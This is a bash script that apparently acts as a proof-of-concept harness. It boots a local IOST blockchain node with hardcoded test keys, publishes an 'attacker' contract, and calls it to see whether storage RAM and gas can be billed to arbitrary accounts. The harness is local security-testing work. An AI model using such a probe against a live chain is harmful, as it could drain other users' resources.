#!/usr/bin/env bash
# Can a published contract bill storage RAM (and gas) to an arbitrary account?
set -u
export LD_LIBRARY_PATH="$PWD/vm/v8vm/v8/libv8/_linux_amd64"
ADMIN_KEY="K1AqHEnk8Y4PEeY2UzyQJEUUgFhDK21tUGsoG49Mrqgx8n69iMWR91UdDYeAr6tWotNEtdSeNiiqguJwZNVP4sB"
PROD_KEY="1rANSfcRzr4HkhbUFZ7L1Zp69JZZHiDDq5v7dNSbbEqeU4jxy3fszV4HGiaLQEyqVpS1dKT9g7zCVRxBVzuiUzB"
IW=(./bin/iwallet -s 127.0.0.1:30002 --chain_id 1020 --account_dir /tmp/iw --expiration 90)
rm -rf /tmp/iw; mkdir -p /tmp/iw
sep() { echo; echo "===== $* ====="; }
head_of() { curl -s -m 5 -X POST 127.0.0.1:30001/getChainInfo -d '{}' >/dev/null; }
maps() { curl -s -m 8 -X POST 127.0.0.1:30001/listContractStorage -d '{"id":"token.iost","limit":100,"storageType":1}'; }
kv() { curl -s -m 8 -X POST 127.0.0.1:30001/listContractStorage -d '{"id":"token.iost","limit":100,"storageType":0}'; }
alive() { kill -0 "$(cat /tmp/node.pid)" 2>/dev/null && echo yes || echo no; }

cat > /tmp/n.yml <<YML
acc:
  id: producer000
  seckey: "$PROD_KEY"
  algorithm: ed25519
genesis: config/genesis
vm:
  jspath: vm/v8vm/v8/libjs/
  loglevel: ""
  maxTxLimitTime: 200
db:
  ldbpath: storageP
p2p:
  listenaddr: 127.0.0.1:30000
  seednodes: []
  chainid: 1020
  version: 1
  datapath: p2pP
  inboundConn: 20
  outboundConn: 10
  adminPort: 30005
rpc:
  enable: true
  gatewayaddr: 127.0.0.1:30001
  grpcaddr: 127.0.0.1:30002
  trytx: false
  exectx: false
  allowOrigins:
    - "*"
debug:
  listenaddr: 127.0.0.1:30003
log:
  filelog:
    path: logsP
    level: info
    enable: true
  consolelog:
    level: info
    enable: true
YML
rm -rf storageP p2pP logsP; mkdir -p storageP p2pP logsP
(./bin/iserver -f /tmp/n.yml > nodeP.log 2>&1 & echo $! > /tmp/node.pid)
for _ in $(seq 1 60); do curl -s -m 2 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | grep -q head_block && break; sleep 2; done
sleep 6
"${IW[@]}" account import admin "$ADMIN_KEY" 2>&1 | tail -1
"${IW[@]}" account import producer000 "$PROD_KEY" 2>&1 | tail -1

sep "token.iost maps at baseline"
maps | head -c 1200; echo
sep "publish attacker contract"
PUB=$("${IW[@]}" publish scripts/attacker_bill.js scripts/attacker_bill.abi --account admin 2>&1)
echo "$PUB" | tail -5
CID=$(echo "$PUB" | grep -o 'Contract[1-9A-HJ-NP-Za-km-z]\{20,\}' | tail -1)
echo "CID=$CID"
[ -z "$CID" ] && { echo "publish failed"; exit 1; }

sep "map/kv state before billing"
maps | /usr/bin/python3 -c "import sys,json;d=json.load(sys.stdin);print(json.dumps(d)[:1500])" 2>/dev/null || maps | head -c 1200
echo

sep "bill admin's RAM from producer000 account"
timeout 60 "${IW[@]}" call "$CID" bill '["admin","a1"]' --account producer000 2>&1 | grep -aE "statusCode|message|SUCCESS|ERROR|returns" | head -8
sep "bill a non-existent account (should fail and reveal the charge target)"
timeout 60 "${IW[@]}" call "$CID" bill '["nosuchuser9999","a2"]' --account producer000 2>&1 | grep -aE "statusCode|message|SUCCESS|ERROR|returns|ram" | head -8
sep "bill the publisher itself (control)"
timeout 60 "${IW[@]}" call "$CID" bill '["producer000","a3"]' --account producer000 2>&1 | grep -aE "statusCode|message|SUCCESS|ERROR|returns|ram" | head -8

sep "map/kv state after billing"
maps | head -c 2000; echo
sep "node alive + ram-related log lines"
echo "  alive=$(alive)"
grep -aiE "pay ram failed|pay gas cost failed|DoPay|has no owner" nodeP.log | tail -8
